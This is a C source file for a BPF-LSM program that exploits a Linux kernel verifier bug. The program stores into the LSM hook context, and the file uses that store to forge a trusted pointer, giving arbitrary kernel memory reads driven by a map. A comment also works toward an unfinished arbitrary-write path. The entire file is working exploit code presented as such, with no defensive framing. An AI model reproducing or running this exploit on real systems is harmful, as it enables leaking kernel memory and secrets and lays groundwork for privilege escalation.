/* Arbitrary kernel READ via the BPF-LSM context-write bug (c42da1d3ba9d).
 *
 * An LSM store into the context passes verification, so we put our own address
 * into the slot the verifier types as the hook's argument and reload it. The
 * memory clobber stops clang CSE'ing the reload away, which would otherwise
 * leave the register a plain scalar.
 *
 * The write half is still open: an LSM program can neither store through a
 * PTR_TO_BTF_ID nor pass one as a writable ARG_PTR_TO_MEM.
 */
#include "vmlinux.h"

#define __uint(name, val) int (*name)[val]
#define __type(name, val) val *name
#define SEC(name) __attribute__((section(name), used))

#define BPF_MAP_TYPE_ARRAY 2

struct payload { __u8 bytes[64]; };

enum { OP_REPORT = 0, OP_PROBE_READ = 1, OP_FORGED_READ = 2, OP_FORGED_WRITE = 3 };

struct ctl {
	__u64 addr;
	__u64 len;
	__u32 op;
	__u32 pad;
	__u64 result;
};

struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__type(key, __u32);
	__type(value, struct ctl);
	__uint(max_entries, 1);
} ctlmap SEC(".maps");

/* Payload source for the write path: bpf_probe_read_kernel() writes to dst,
 * so passing the forged address as dst turns it into an arbitrary write. */
struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__type(key, __u32);
	__type(value, struct payload);
	__uint(max_entries, 1);
} srcmap SEC(".maps");

static long (*bpf_probe_read_kernel)(void *dst, __u32 size, const void *src)
	= (void *)113;
static void *(*bpf_map_lookup_elem)(const void *map, const void *key)
	= (void *)1;

SEC("lsm/file_open")
int probe(void *ctx)
{
	__u32 zero = 0;
	struct ctl *c = bpf_map_lookup_elem(&ctlmap, &zero);
	struct file *real;
	struct file *forged;
	__u64 value = 0;
	long r;

	if (!c)
		return 0;

	real = *(struct file **)ctx;

	if (c->op == OP_REPORT) {
		c->result = (__u64)(unsigned long)real;
		return 0;
	}

	/* Plain arbitrary read: the program's unsafe_ptr arg takes a scalar. */
	if (c->op == OP_PROBE_READ) {
		r = bpf_probe_read_kernel(&value, sizeof(value),
					  (const void *)(unsigned long)c->addr);
		c->result = value;
		c->len = (r < 0) ? (uint64_t)(-r) : 0;   /* backend error, if any */
		return 0;
	}

	/* FORGE: write our own address into the slot the verifier types as
	 * `struct file *`. The store itself is the bug. */
	*(__u64 *)ctx = c->addr;
	asm volatile("" :: "r"(ctx) : "memory");

	/* Reload so the verifier re-types this register as a trusted pointer. */
	forged = *(struct file **)ctx;

	if (c->op == OP_FORGED_READ) {
		r = bpf_probe_read_kernel(&value, sizeof(value),
					  (const void *)forged);
		c->result = ((__u64)(r < 0 ? -r : (unsigned long)r) << 32) | value;
		return 0;
	}

	if (c->op == OP_FORGED_WRITE) {
		/* NOT YET WORKING: both routes to a write are closed for an
		 * LSM program. Direct BTF store -> "only read is supported"
		 * (non-alloc object, no btf_struct_access). Program destination ->
		 * ARG_PTR_TO_MEM is "(stack, packet, map value)" and any
		 * PTR_TO_BTF_ID base type is rejected for writable-mem args. */
		c->result = 0xffffffffULL;
		return 0;
	}

	return 0;
}

char _license[] SEC("license") = "GPL";